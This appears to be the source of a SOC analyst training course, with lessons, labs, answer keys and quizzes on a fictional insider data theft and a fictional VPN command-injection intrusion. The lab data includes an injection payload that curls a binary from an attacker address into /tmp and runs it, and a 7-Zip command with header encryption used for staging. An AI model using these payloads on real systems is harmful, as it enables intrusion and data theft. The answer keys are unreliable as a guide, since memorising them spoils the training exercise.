<p><strong>Sanctioned versus unsanctioned.</strong> A cloud access security broker (CASB) classifies cloud apps. Kestrel's sanctioned storage is its own Microsoft 365 tenant and named supplier portals. A personal storage account is unsanctioned even if the same vendor also sells a business version. The deciding detail is often the <em>account or tenant</em>, not the app: an upload to <code>kestrelmfg-my.sharepoint.com</code> stays inside Kestrel; an upload to a personal account does not.</p>
<p><strong>Same behavior, different verdict.</strong> Today's queue deliberately contains look-alikes: a mass file deletion, a large upload to a third party, a confidential file going to the cloud. For each one, ask the same questions you ask of the insider alerts: is there an approved change or project, is the destination sanctioned, does the activity fit the person's role, and does the timing fit their normal pattern?</p>
<div class="callout"><strong>Analyst tip:</strong> Build the timeline before you write anything. Insider cases often begin earlier than the loudest alert. The first event, not the biggest one, tells investigators when intent started.</div>
<div class="callout"><strong>Exam tip:</strong> When a CySA+ question involves a suspected insider, answers that confront the user, wipe the device or disable the account immediately are usually wrong. Preserving evidence and involving HR and Legal through the incident process is usually right.</div>
` },
      lab: {
        title: 'Shift 2 queue: 9 alerts, one insider case',
        intro: `<p>Tuesday 2027-04-13, day shift. The queue holds 9 alerts (KST-14011 to KST-14019), including the one the night shift held for you. The evidence for restricted case PB07-0413 is in three tools:</p>
<ul>
<li><strong>Kestrel Identity Admin:</strong> anovak's sign-ins, mailbox audit and directory audit.</li>
<li><strong>Kestrel Search:</strong> the KST-FS-01 share audit (<code>index=wineventlog EventCode=5145</code>), the CASB export (<code>index=casb</code>) and the Microsoft 365 audit log (<code>index=cloud sourcetype=o365:management:activity</code>).</li>
<li><strong>Kestrel EDR:</strong> KST-LT-0552 and two engineering hosts that handled the same product data for approved reasons.</li>
</ul>
<p>Under PB-07 you read, search and preserve. You do not act on the account or the laptop. Log times are <strong>UTC</strong>; the console is in CDT (UTC-5).</p>`,
        steps: [
          { text: 'Read the handoff and the PB-07 rules, then skim all 9 alerts in the w14-shift2 queue and sort them into a timeline before triaging.', min: 4 },
          { text: 'In Kestrel Identity Admin, open anovak. Read his sign-ins for the week and find where Monday night differs, then check the mailbox audit and his inbox rules. Answer tasks 1 and 2. Take no response action.', min: 8 },
          { text: 'In Kestrel Search, count the Monday-night SharePoint downloads and the files anovak read from KST-FS-01 on Tuesday morning (tasks 3 and 4).', min: 8 },
          { text: 'In Kestrel EDR, walk KST-LT-0552 from the first PowerShell window of the morning: the copy, the USB attempt, the archive, the deletion and the uploads (tasks 5 to 7). Compare KST-LT-0402 and KST-ENG-WS-024, then collect a triage package from KST-LT-0552 for the case.', min: 12 },
          { text: 'In Kestrel Search, read anovak\'s CASB activity and separate archive volumes, Kestrel files, personal files and failed uploads (tasks 8 and 9).', min: 6 },
          { text: 'Triage all 9 alerts in the SOC Console. In each note, write observations only, cite the tool evidence and name the restricted case where one applies.', min: 31 },
          { text: 'As shift lead, answer task 10.', min: 2 }
        ],
        console: 'w14-shift2',
        tools: [
          { id: 'identity', scenario: 'w14-shift2-anovak', user: 'anovak', label: 'Open anovak in Kestrel Identity Admin' },
          { id: 'edr', scenario: 'w14-shift2-lt0552', view: 'host', host: 'KST-LT-0552', label: 'Open KST-LT-0552 in Kestrel EDR' }
        ],
        search: { datasets: ['w14-kst-fs-01-5145-2027-04-13', 'w14-kst-casb-2027-04-13', 'w14-kst-m365-audit-2027-04-12-13'], query: 'index=casb user="anovak@kestrelmfg.example" | table _time, activity, file, size_bytes, label, result', earliest: '04/12/2027:00:00:00', latest: '04/14/2027:00:00:00' },
        tasks: [
          { q: 'Identity Admin: at what time (CDT) did anovak\'s first sign-in from an unmanaged device start the Monday-night activity? (HH:MM)', accept: ['21:31', '9:31 pm', '09:31 pm', '21:31 cdt', '21:31:40', '9:31pm'], hint: 'Open anovak\'s sign-ins and look for rows with no device name, outside office hours. Logs are UTC.', explain: 'At 02:31:40 UTC on Tuesday (21:31 CDT Monday) anovak signed in to OfficeHome from 198.51.100.196, a home connection, in Edge on a device Kestrel does not manage. MFA succeeded on his own phone. Every earlier sign-in that week came from KST-LT-0552 at the office.' },
          { q: 'Identity Admin: anovak created an inbox rule that night. To what address does it forward mail?', accept: ['alex.novak.home@personalmail.example'], hint: 'Mailbox audit (New-InboxRule) or the Inbox rules panel on his user page.', explain: 'Rule "PX", created at 21:34 CDT from the same home IP, forwards any mail mentioning PX-400 or PumpLine to alex.novak.home@personalmail.example. No alert in the queue caught it. It is a second, ongoing channel, so it goes in the case summary for HR and Legal to decide on; under PB-07 you do not remove it yourself.' },
          { q: 'Kestrel Search: how many FileDownloaded events did anovak\'s account generate on the PumpLine-X SharePoint site from 198.51.100.196?', accept: ['386', '386 events'], hint: 'index=cloud sourcetype=o365:management:activity Operation=FileDownloaded ClientIP=198.51.100.196 | stats count', explain: '386 FileDownloaded events between 21:40 and 21:55 CDT, all with IsManagedDevice False, one per file: 386 different paths. (dc(SourceFileName) shows 382 because four file names exist in two folders each; count distinct SourceRelativeUrl plus SourceFileName to see 386.) His normal pattern is a handful a day from KST-LT-0552.' },
          { q: 'Kestrel Search: how many distinct files did anovak read from \\\\KST-FS-01\\Engineering on Tuesday morning?', accept: ['1146', '1,146'], hint: 'Use the 5145 search from the briefing.', explain: '1,146 distinct files under PumpLine-X between 06:49:10 and 06:56:52 CDT. Because the archive is encrypted, this count is how the investigators know what went into it.' },
          { q: 'Kestrel EDR: into which local folder did robocopy copy PumpLine-X?', accept: ['C:\\Users\\anovak\\Documents\\px', 'C:\\Users\\anovak\\Documents\\px\\', 'Documents\\px', 'px'], hint: 'The command line of Robocopy.exe on KST-LT-0552, child of the first PowerShell window.', explain: 'robocopy \\\\KST-FS-01\\Engineering\\PumpLine-X C:\\Users\\anovak\\Documents\\px /E: the staging folder (T1074.001). 7-Zip archived that folder and PowerShell then deleted all 1,146 files in it.' },
          { q: 'Kestrel EDR: which 7-Zip switch hides the file names inside the archive?', accept: ['-mhe=on', 'mhe=on', '-mhe', 'mhe'], hint: 'The alert only shows the start of the command line. Read the full one on 7z.exe.', explain: '-mhe=on encrypts the archive headers, so the list of file names cannot be read without the password. -p alone encrypts file contents but leaves names visible.' },
          { q: 'Kestrel EDR: which process sent the uploads to drive.personalcloud.example?', accept: ['msedge.exe', 'msedge', 'edge', 'microsoft edge'], hint: 'Search type:network domain:drive.personalcloud.example on KST-LT-0552.', explain: 'msedge.exe, through the web proxy: the uploads were done by hand in the browser, not by a script. Its file reads show the three archive volumes, the labeled files and two personal files being picked up.' },
          { q: 'Kestrel Search: how many archive volumes did anovak upload successfully?', accept: ['3', 'three'], hint: 'index=casb user="anovak@kestrelmfg.example" file="*.7z.*" result=success', explain: 'Three volumes (.001, .002 and .003). -v1000m produced two full 1,048,576,000-byte volumes and a smaller final one.' },
          { q: 'Kestrel Search: how many distinct Kestrel files (not archive volumes, not personal files) were uploaded successfully as individual files?', accept: ['9', 'nine'], hint: 'Filter on the Kestrel label and result=success, then count distinct file names.', explain: 'GA.SLDDRW, impeller, volute (succeeded on retry), shaft, seal-housing, assembly, test-report_Q1.pdf, BOM_rev7.xlsx and bearing-spec.pdf: 9 files. motor-mount failed on quota and was not retried, so it did not leave.' },
          { q: 'How many of the 9 alerts in the queue belong to the insider case?', accept: ['5', 'five'], hint: 'Check user, host and timing. Exclude anything covered by a change ticket or an approved project.', explain: 'KST-14011 (USB), 14012 (file server copy), 14013 (archive), 14014 (upload) and 14015 (SharePoint download) are one case. 14016 (corporate OneDrive), 14017 (approved supplier portal), 14018 (svc_scan rotation) and 14019 (archive cleanup change) are not.' }
        ]
      },
      check: { questions: [
        { q: 'A Tier 1 analyst confirms that a departing engineer\'s account uploaded labeled design files to a personal cloud account an hour ago. What should the analyst do FIRST?', options: ['Message the engineer to ask whether the upload was approved, and record the answer in the ticket', 'Disable the engineer\'s account immediately so no more files can leave tonight', 'Escalate in a restricted case and request log preservation and an EDR triage collection', 'Post the details in the SOC team channel so everyone watches for more uploads'], answer: 2, explain: 'Insider cases go to Tier 2 in a restricted case with evidence preserved. Contacting the user risks tipping them off; account action is an HR and Legal timing decision; broadcasting the name breaks need to know.' },
        { q: 'An EDR alert shows: 7z.exe a -t7z -v1000m -p -mhe=on C:\\Users\\anovak\\Documents\\Q1_timesheet_backup.7z C:\\Users\\anovak\\Documents\\px\\*. What does -mhe=on add?', options: ['It applies maximum LZMA2 compression, so the archive is as small as possible', 'It encrypts the archive headers so file names are hidden without the password', 'It splits the archive into 1000 MB volumes so each part stays under upload limits', 'It securely deletes the source files after they are added to the archive'], answer: 1, explain: '-mhe=on is header encryption. -v1000m splits into volumes; -p sets the password. 7-Zip has a separate -sdel switch for deleting source files.' },
        { q: 'Which Windows event ID on a file server records detailed access checks against files in a share, when detailed file share auditing is enabled?', options: ['4625', '4720', '4740', '5145'], answer: 3, explain: '5145 is "A network share object was checked to see whether client can be granted desired access", which includes the relative target file name. 4625 is a failed logon, 4720 an account creation, 4740 a lockout.' },
        { q: 'A DLP rule titled "Confidential file uploaded to external cloud storage" fires when an engineer saves a labeled file to kestrelmfg-my.sharepoint.com, Kestrel\'s own OneDrive tenant. What is the BEST disposition and fix?', options: ['False positive; scope the rule by tenant so Kestrel\'s own tenant is excluded', 'True positive; escalate to Tier 2, since labeled data left the engineer\'s device', 'Benign true positive; disable the rule, since engineers save files there daily', 'False negative; add more keywords so the rule catches personal tenants too'], answer: 0, explain: 'The alert claims data went to external storage, and it did not. That is a false positive. The fix is narrow: the rule should match the tenant, not the domain suffix, so personal or other-tenant uploads still alert.' },
        { q: 'A CASB export lists a user\'s uploads, including a resume and a personal tax return alongside company drawings. How should the analyst handle the personal files?', options: ['Download and open them to check for signs of collusion with a new employer', 'Delete them from the export, since personal files are outside the investigation', 'Record them by name and size for scope, without opening or describing them', 'Forward them to HR so employee relations can decide how to handle them'], answer: 2, explain: 'They are part of the activity record, so they stay in the evidence, but their contents are not Kestrel\'s business. Minimal handling protects privacy and the investigation\'s credibility.' },
        { q: 'What does a chain of custody record establish for evidence collected in an insider case?', options: ['Who collected, handled and stored it, when, and that it was not altered', 'Which ATT&CK techniques the evidence supports and how they were mapped', 'The severity assigned to the incident and who approved each change to it', 'Which users are allowed to view the restricted ticket and its attachments'], answer: 0, explain: 'Chain of custody documents every hand the evidence passed through, with times and integrity checks such as hashes, so it can be relied on in disciplinary or legal action.' },
        { q: 'Which ticket sentence is MOST appropriate in an insider investigation?', options: ['Alex is clearly stealing our designs for his new employer; the timing of his resignation and the late-night uploads prove intent', 'The anovak account uploaded 9 labeled files and 3 encrypted archive volumes to drive.personalcloud.example, 07:13-07:38 CDT', 'Suspect is a disgruntled employee who was passed over for promotion and is likely taking files to a competitor', 'HR should terminate him today and revoke all access before he can take anything else from the engineering share'], answer: 1, explain: 'Tickets record observed account activity with times and destinations. Motive, identity at the keyboard and consequences are for the investigation and HR, and opinions in a ticket can harm the case.' },
        { q: 'The M365 audit log shows 386 files downloaded from a SharePoint site to an unmanaged personal device. Conditional Access allowed browser-only sessions but did not restrict downloads. Which control would BEST prevent a repeat?', options: ['Require a longer password and more frequent password changes for SharePoint', 'Block all SharePoint access from outside the office network', 'Add the user to a watchlist so future downloads raise an alert', 'Apply session controls that block downloads on unmanaged devices'], answer: 3, explain: 'The gap is that unmanaged devices could download. Session controls (app-enforced restrictions) let people view files in the browser while blocking download, print and sync. Blocking all remote access would break legitimate work.' },
        { q: 'Under Kestrel\'s standing rule, which situation turns a departing-employee exfiltration case from P2 into P1?', options: ['The files total more than 1 GB, which exceeds the bulk-exfiltration threshold', 'The upload happened outside business hours, after the resignation was announced', 'The data includes customer personal data or export-controlled technical data', 'The user is a senior engineer with access to the full product design library'], answer: 2, explain: 'Regulated data, or signs of an outside party, raise the case to P1 because they bring legal notification duties or an active adversary. Size, timing and seniority affect scope, not the severity tier.' },
        { q: 'On the same day as an insider case, a supplier quality engineer uploads 42 labeled drawings of the same product to a supplier portal. Which evidence BEST supports closing it as benign?', options: ['The engineer has worked at Kestrel for ten years with a clean record and no resignation or performance issues on file', 'An approved RFQ ticket covers it, the portal is sanctioned under contract and NDA, and the work fits the engineer\'s role', 'The upload happened during business hours from the engineer\'s managed laptop on the corporate network', 'The files were fewer and smaller than the insider\'s files, so the volume does not suggest bulk exfiltration'], answer: 1, explain: 'Authorization, a sanctioned destination and role fit are what make the transfer benign. Tenure, timing and size alone do not.' }
      ] },
      submit: {
        prompt: 'Write the restricted case summary for Tier 2, the SOC manager and the named HR and Legal contacts. Use the case code PB07-0413 instead of the employee\'s name in the summary line. Include: what data, how much, where it went, and when it started (CDT); the five linked alerts in time order with their ATT&CK techniques; the blocked USB attempt and why it matters; the forwarding rule you found in Identity Admin that no alert caught; evidence preserved or to be preserved (including your EDR triage package); the control gap that allowed the Monday-night download; and what you deliberately did not do under PB-07.',
        minWords: 200,
        rubric: [
          'States the scope correctly: 386 SharePoint downloads, 1,146 files staged and archived into 3 uploaded volumes, plus 9 individual labeled files; one file failed and did not leave; a forwarding rule for PX-400 mail is still active',
          'Timeline in CDT starts with the Monday 21:31 unmanaged sign-in, the 21:34 inbox rule and the 21:40 downloads (KST-14015), and correctly converts the UTC log times',
          'Writes observations rather than conclusions and records personal files by name only',
          'Lists evidence preservation and the PB-07 restrictions (no user contact, no unilateral account action, restricted visibility)',
          'Names a specific control gap and fix, such as blocking downloads on unmanaged devices'
        ]
      }
    },
    {
      n: 3,
      title: 'Shift 3: emergency vulnerability',
      summary: 'A new CISA KEV entry for Kestrel\'s VPN appliance, with signs of exploitation.',
      learn: { html: `
<p>Today starts as a vulnerability management problem and turns into an incident. Yesterday CISA added a vulnerability in Kestrel's VPN appliance to its Known Exploited Vulnerabilities catalog. The fix was scheduled for 09:00 this morning. The question for your shift is not only "is it patched yet?" but "did someone get in before we patched?"</p>
<p><strong>Fictional scenario:</strong> the vendor, product and CVE in this shift are invented. <strong>CVE-2027-0000</strong> is a course placeholder, not a real identifier, and "Ridgeline SecureGate" is not a real product. The workflow is the one you would follow for a real edge-device KEV entry.</p>

<h4>Shift handoff from the night shift</h4>
<pre class="data">SHIFT HANDOFF   MDR night shift to Kestrel day shift   Wed 2027-04-14 07:00 CDT
Open incidents:     PB07-0413 (restricted, Tier 2). No SOC action needed.
Vulnerability:      CVE-2027-0000 (fictional) on KST-VPN-01, KEV-listed Tue 2027-04-13.
                    Mitigation SG-MIT-0413 scheduled CHG-2323, today 09:00-09:30 CDT
                    (window chosen to avoid dropping Plant 1 and Plant 2 night-shift VPN users).
Overnight:          1 alert rated Low: outbound HTTP from KST-VPN-01 at 01:54 CDT,
                    "possible vendor update check". Left in queue for review.
Changes:            CHG-2321 emergency DMZ scan for CVE-2027-0000, 07:30-08:00 CDT
On call:            Tier 2 lead Marcus Chen; SOC manager Dana Whitfield; CISO Priya Natarajan
                    asked to be told immediately of any sign of exploitation.</pre>
<p>Read that overnight line twice. A VPN appliance that talks to the internet on its own, a few hours after its vulnerability was published as actively exploited, is not a routine update check until proven otherwise. The night analyst did not connect the alert to the KEV entry. Connecting things is your job today.</p>

<h4>What is going on at Kestrel</h4>
<ul>
<li><strong>KST-VPN-01</strong> (172.16.10.5 in the DMZ, public 203.0.113.12) terminates every remote-access session: home workers, plant engineers, and outside OT vendors who support the plant equipment. It authenticates users against Active Directory using an LDAP bind account, <code>svc_vpnldap</code>, whose password is stored in the appliance configuration.</li>
<li><strong>The appliance has no EDR.</strong> Like most edge devices, it runs a vendor operating system you cannot install agents on. Your visibility is its own logs (web, audit, VPN sessions, all in UTC), the Zeek and Suricata sensor watching the DMZ, the firewall, and a vendor-supplied integrity checker that compares files against the known-good firmware.</li>
<li><strong>Everyone is looking at the VPN.</strong> Internet research projects and criminals scan for newly announced edge-device bugs within hours. Kestrel's own scanner is testing it too. Expect several alerts about the same appliance that mean very different things.</li>
</ul>

<h4>Reading the vulnerability</h4>
<table>
<tr><th>Source</th><th>What it tells you</th><th>Today</th></tr>
<tr><td>CVSS 4.0 base score</td><td>Technical severity of the flaw. Base metrics include attack vector (AV), attack complexity (AC), attack requirements (AT), privileges required (PR), user interaction (UI), and impact on the vulnerable system (VC, VI, VA) and subsequent systems (SC, SI, SA).</td><td>9.3 Critical: network, low complexity, no privileges, no user interaction</td></tr>
<tr><td>EPSS</td><td>The estimated probability that exploitation activity for this CVE will be observed in the next 30 days.</td><td>0.91</td></tr>
<tr><td>CISA KEV</td><td>CISA has reliable evidence the vulnerability is being exploited in the wild, and there is clear remediation guidance. Binding on US federal civilian agencies under BOD 22-01; a strong priority signal for everyone else.</td><td>Listed 2027-04-13</td></tr>
<tr><td>SSVC</td><td>A decision tree (Exploitation, Automatable, Technical Impact, Mission and Well-being) that ends in Track, Track*, Attend or Act.</td><td>Active, automatable, total, high: <strong>Act</strong></td></tr>
</table>
<p>CVSS tells you how bad the flaw could be. EPSS and KEV tell you how likely it is that someone is using it. For an internet-facing appliance, a KEV entry changes the question from "when do we patch" to "were we already hit".</p>

<h4>Kestrel emergency vulnerability SOP (VM-03)</h4>
<ol>
<li><strong>Confirm exposure:</strong> is the affected product and version present, and is the vulnerable interface reachable from the internet?</li>
<li><strong>Mitigate fast:</strong> KEV entries on internet-facing assets must be patched or mitigated within 24 hours, or the asset isolated.</li>
<li><strong>Hunt in parallel, not after:</strong> search the appliance logs for the vendor's indicators back to before the CVE was published, run the integrity checker, and review outbound connections from the appliance and new sessions from the VPN pool.</li>
<li><strong>If there is any sign of exploitation, it is an incident.</strong> Open a P1, escalate to Tier 2, notify the CISO, and preserve the appliance's logs and integrity output before anyone patches or reboots it.</li>
<li><strong>Patching is not remediation of a compromise.</strong> The patch closes the door. It does not remove accounts the attacker created, files they dropped, sessions they opened or credentials they stole.</li>
</ol>

<h4>Communication expectations for a P1</h4>
<ul>
<li>Escalate by phone or bridge, not only in the ticket: P1 response time is 15 minutes. Tag Marcus Chen; Dana Whitfield informs CISO Priya Natarajan.</li>
<li>Status every 30 minutes. Lead with what is known to be affected, then what is being done, then what decision is needed.</li>
<li>Some decisions are not yours. Taking the VPN offline drops plant engineers and OT vendors; that is a business decision for the incident commander with the CIO and CISO. Your job is to give them facts that make the decision easy: "an account nobody at Kestrel created has an open VPN session right now" is a fact that makes it easy.</li>
<li>Coordinate before changing the appliance. If IT applies a mitigation or reboots during an investigation, write down exactly when, so investigators know which evidence came before and after.</li>
</ul>

<h4>Technique refresher: how edge devices get used</h4>
<p>A typical edge-device intrusion runs: exploit the public interface (<strong>T1190</strong>), pull down a tool (<strong>T1105 Ingress Tool Transfer</strong>, often curl or wget from the appliance itself), create a local admin account for a way back in (<strong>T1136.001</strong>), export the configuration to harvest stored credentials (<strong>T1552.001 Credentials In Files</strong>), then use the VPN itself as the way into the network (<strong>T1133 External Remote Services</strong>). Once inside, the attacker scans (<strong>T1046 Network Service Discovery</strong>) and queries Active Directory with the stolen credentials (<strong>T1078 Valid Accounts</strong>, <strong>T1087.002 Domain Account discovery</strong>).</p>
<p>Command injection in a web interface usually shows up in the web log as shell metacharacters inside a parameter. A semicolon ends one command and starts another; URL-encoded it appears as <code>%3B</code>. So <code>target=127.0.0.1%3Bid</code> asks the appliance to ping 127.0.0.1 and then run <code>id</code>. A 200 response with a small body is often the only sign it worked.</p>
<p>Not every request with the right path is an attack on you. Today you must separate four groups in the same logs:</p>
<table>
<tr><th>Who</th><th>What it looks like</th><th>Typical disposition</th></tr>
<tr><td>Internet research scanners</td><td>Version checks such as <code>/portal/version.json</code>, no exploit payload</td><td>True positive reconnaissance, P4</td></tr>
<tr><td>Kestrel's own scanner (10.20.5.40)</td><td>Exploit check with a harmless marker such as <code>echo vscan-7731</code>, under a change ticket</td><td>Benign true positive, P4</td></tr>
<tr><td>Opportunistic credential attacks</td><td>Many usernames, one try each, against the VPN login page</td><td>True positive, rated on success or failure</td></tr>
<tr><td>The real intruder</td><td>Payloads that download and run tools, followed by new accounts, sessions and internal activity</td><td>True positive, P1</td></tr>
</table>
<p>The clock matters more than usual. Appliance logs are in UTC; the console is in CDT. The vendor's indicators and CISA's guidance are written in UTC. Build your timeline in one zone and convert once.</p>
<div class="callout"><strong>Analyst tip:</strong> For any edge-device KEV, ask three questions of the appliance: did it make outbound connections it never makes, did any account appear that nobody created, and did any VPN session come from an account that is not in Active Directory? Each one is cheap to check and any yes means incident.</div>
<div class="callout"><strong>Exam tip:</strong> Expect CySA+ questions that contrast CVSS, EPSS and KEV. CVSS measures severity, EPSS estimates likelihood of exploitation, and KEV confirms exploitation is already happening. When a question asks what to fix FIRST, an actively exploited, internet-facing vulnerability usually beats a higher CVSS score on an internal system.</div>
` },
      lab: {
        title: 'Shift 3 queue: 10 alerts, one edge-device intrusion',
        intro: `<p>Wednesday 2027-04-14, day shift. The queue holds 10 alerts (KST-14020 to KST-14029). KST-VPN-01 runs no EDR agent, so today you work from what can see it:</p>
<ul>
<li><strong>Kestrel Vulnerability Scanner:</strong> last week's routine DMZ scan and this morning's CHG-2321 emergency scan.</li>
<li><strong>Kestrel Search:</strong> the appliance's own web, authentication, audit and VPN session logs (<code>index=dmz sourcetype=securegate</code>, field <code>log</code> tells them apart) and the DMZ sensor's conn.log of every connection the appliance started (<code>index=network sourcetype=zeek:conn</code>), 2027-04-13 12:00 to 2027-04-14 20:00 UTC.</li>
<li><strong>Kestrel EDR:</strong> the two domain controllers the appliance authenticates against.</li>
</ul>
<p>Appliance, sensor and EDR times are <strong>UTC</strong>; the console is in CDT (UTC-5). The advisory summary is below.</p>`,
        steps: [
          { text: 'Read the handoff and the advisory summary, then skim all 10 alerts in the w14-shift3 queue and mark which ones involve KST-VPN-01, 192.0.2.177 or the VPN pool.', min: 4 },
          { text: 'In Kestrel Vulnerability Scanner, compare last week\'s DMZ scan with the CHG-2321 scan (History tab) and read the Output of the two new Critical findings. Check whether KST-WEB-01 is affected. Answer tasks 1 and 2.', min: 8 },
          { text: 'In Kestrel Search, find every request to the diagnostic API, separate the attacker from the scanner, and decode the attacker\'s payloads (tasks 3 and 4). Then read the audit events.', min: 12 },
          { text: 'Follow the attacker into the VPN session log and the conn.log (tasks 5 to 7).', min: 10 },
          { text: 'In Kestrel EDR, scope what the VPN pool address and svc_vpnldap did on the two domain controllers (task 8).', min: 8 },
          { text: 'Triage all 10 alerts in the SOC Console. For each alert about the appliance, say which of the four groups in the briefing it belongs to and which tool evidence decided it.', min: 33 },
          { text: 'As shift lead, answer task 9.', min: 2 }
        ],
        console: 'w14-shift3',
        tools: [
          { id: 'scanner', scenario: 'w14-shift3-dmz', label: 'Open the DMZ scans in Kestrel Vulnerability Scanner' },
          { id: 'edr', scenario: 'w14-shift3-dc', label: 'Open the domain controllers in Kestrel EDR' },
          { id: 'decoder', label: 'Open CyberChef (URL decode)' }
        ],
        search: { datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14', 'w14-kst-nsm-dmz-conn-vpn01-2027-04-13-14'], query: 'index=dmz sourcetype=securegate log=web uri_path="/portal/api/v2/diag/*" | table _time, src_ip, uri_query, status, bytes', earliest: '04/13/2027:00:00:00', latest: '04/15/2027:00:00:00' },
        data: `<h4>Advisory summary (fictional)</h4>
<table>
<tr><th>Field</th><th>Value</th></tr>
<tr><td>CVE</td><td>CVE-2027-0000 (fictional course placeholder)</td></tr>
<tr><td>Product</td><td>Ridgeline SecureGate SSL VPN (fictional), versions 9.0 to 9.4.2; fixed in 9.4.3</td></tr>
<tr><td>Weakness</td><td>OS command injection (CWE-78) in the unauthenticated portal diagnostic API, <code>/portal/api/v2/diag/ping</code>, parameter <code>target</code></td></tr>
<tr><td>CVSS 4.0</td><td>9.3 Critical, CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N</td></tr>
<tr><td>EPSS</td><td>0.91</td></tr>
<tr><td>CISA KEV</td><td>Added 2027-04-13. Known ransomware campaign use: Unknown. Required action: apply mitigations per vendor instructions or discontinue use.</td></tr>
<tr><td>Vendor indicators</td><td>Shell metacharacters (<code>;</code> or <code>%3B</code>) in <code>target</code>; unexpected admin accounts; files in <code>/tmp</code> not in firmware; outbound connections from the appliance</td></tr>
<tr><td>Interim mitigation</td><td>SG-MIT-0413 disables the diagnostic API</td></tr>
</table>`,
        tasks: [
          { q: 'Kestrel Vulnerability Scanner: compare the 2027-04-07 weekly DMZ scan with the CHG-2321 scan. How many results are New?', accept: ['2', 'two'], hint: 'Use Compare with the older scan first. Both scans used the same policy and targets, so every difference is real.', explain: 'Two, both on 172.16.10.5: the active check for CVE-2027-0000 and the version check (9.4.2 is below the fixed 9.4.3). The test for this CVE entered the scanner feed on 2027-04-13, so last week\'s scan could not have found it. Nothing new appeared on KST-WEB-01.' },
          { q: 'Kestrel Vulnerability Scanner: according to the Output of the CVE-2027-0000 active check, as which user do injected commands run on the appliance?', accept: ['root', 'uid=0(root)', 'uid=0'], hint: 'Open the vulnerability and read its Output section, not the Description.', explain: 'The scanner\'s harmless echo came back with uid=0(root): anything injected runs as root. That is why the attacker could create a super-admin and read the full configuration, and why the appliance must be rebuilt, not just patched.' },
          { q: 'Kestrel Search: at what time in CDT was the first successful exploit request? (HH:MM)', accept: ['01:52', '1:52', '01:52 cdt', '1:52 cdt', '01:52:10', '1:52:10', '1:52 am', '01:52 am'], hint: 'Diagnostic API requests with a %3B in uri_query, excluding KST-VSCAN-01 (10.20.5.40). The log is UTC; CDT is UTC-5.', explain: 'The first injection (target=127.0.0.1%3Bid) from 192.0.2.177 is at 06:52:10 UTC with a 200 response, which is 01:52:10 CDT, about seven hours before the planned 09:00 mitigation window.' },
          { q: 'Kestrel Search: decode the attacker\'s second request. What file path did curl write the payload to?', accept: ['/tmp/.sgd', 'tmp/.sgd'], hint: 'Pipe the requests through eval cmd=urldecode(uri_query), or paste the value into CyberChef.', explain: 'target=127.0.0.1;curl -so /tmp/.sgd http://192.0.2.177/sgd saved the ELF payload as /tmp/.sgd; the third request made it executable and started it in the background (chmod +x /tmp/.sgd;/tmp/.sgd &).' },
          { q: 'Kestrel Search: which VPN account was assigned 10.60.9.14?', accept: ['sgsupport-vpn'], hint: 'index=dmz sourcetype=securegate log=vpn assigned_ip=10.60.9.14', explain: 'sgsupport-vpn, a local-realm account created at 07:24:05 UTC by the rogue admin sgsupport. It connected from 192.0.2.177 with no MFA. Every real Kestrel user is in the AD realm.' },
          { q: 'Kestrel Search: how long did that VPN session last, in seconds?', accept: ['1653', '1,653', '1653 seconds', '1653s'], hint: 'The session_end event carries duration_s.', explain: '1,653 seconds (27 minutes 33 seconds), from 07:31:18 to 07:58:51 UTC (02:31 to 02:58 CDT). The scan and the LDAP queries in KST-14023 and KST-14024 fall inside it.' },
          { q: 'Kestrel Search: besides port 80, on which port did KST-VPN-01 open connections to 192.0.2.177?', accept: ['443', 'tcp/443', '443/tcp'], hint: 'index=network sourcetype=zeek:conn id.orig_h=172.16.10.5 id.resp_h=192.0.2.177', explain: 'Three long-lived connections to 192.0.2.177:443 started after /tmp/.sgd ran: 06:54:03 UTC (70 minutes), 10:12:40 UTC (25 minutes) and 14:40:11 UTC. The appliance otherwise only talks to the domain controllers and its vendor\'s update server, so this is the implant calling home. The last one starts half an hour after the 09:06 CDT mitigation, which proves the mitigation did not remove it.' },
          { q: 'Kestrel EDR: how many processes ran under svc_vpnldap on either domain controller?', accept: ['0', 'zero', 'none', 'no processes'], hint: 'Search type:process user:*svc_vpnldap across all hosts, then look at what 10.60.9.14 did instead.', explain: 'None. 10.60.9.14 logged on to KST-DC-01 over the network as svc_vpnldap, ran LDAP searches and opened IPC$, but started nothing. That limits today\'s internal scope to discovery with a stolen credential, which is what lets Tier 2 reset the account rather than rebuild the domain controllers.' },
          { q: 'How many of the 10 alerts in the queue belong to the intrusion?', accept: ['5', 'five'], hint: 'Count alerts showing 192.0.2.177, sgsupport, 10.60.9.14 or svc_vpnldap, plus the KEV exposure.', explain: 'KST-14020 (payload download), 14021 (KEV exposure with integrity findings), 14022 (rogue admin), 14023 (scan from the VPN pool) and 14024 (svc_vpnldap enumeration). The scanner, research probes, password spray, admin mitigation and website rule hit are separate.' }
        ]
      },
      check: { questions: [
        { q: 'A vulnerability on an internet-facing appliance has just been added to the CISA KEV catalog. What does the KEV listing tell the analyst that a CVSS score does not?', options: ['How difficult the vendor patch is to install on production systems', 'That the vulnerability is confirmed to be exploited in the wild', 'The probability that the flaw will be exploited in the next 30 days', 'How many systems in the company run the affected version'], answer: 1, explain: 'KEV is about confirmed exploitation. CVSS measures technical severity; EPSS estimates the probability of exploitation activity in the next 30 days; asset counts come from your own inventory and scans.' },
        { q: 'What does an EPSS score of 0.91 mean?', options: ['The CVSS base score is 9.1, which puts the vulnerability in the Critical severity band', 'Ninety-one percent of internet-facing systems that run the product are vulnerable to it', 'A 91% estimated chance that exploitation activity for the CVE is seen in the next 30 days', 'The vendor rates its fix 91% effective at blocking known exploitation of the CVE in the wild'], answer: 2, explain: 'EPSS is a probability of observed exploitation activity in the next 30 days, from 0 to 1. It is not a severity score.' },
        { q: 'In CVSS 4.0, which base metric was added to capture conditions outside the attacker\'s control that must exist for the attack to work?', options: ['Attack Requirements (AT)', 'Attack Complexity (AC)', 'Scope (S)', 'Exploit Maturity (E)'], answer: 0, explain: 'Attack Requirements is new in CVSS 4.0. Scope from 3.1 was replaced by separate subsequent-system impact metrics, and Exploit Maturity is a threat metric, not a base metric.' },
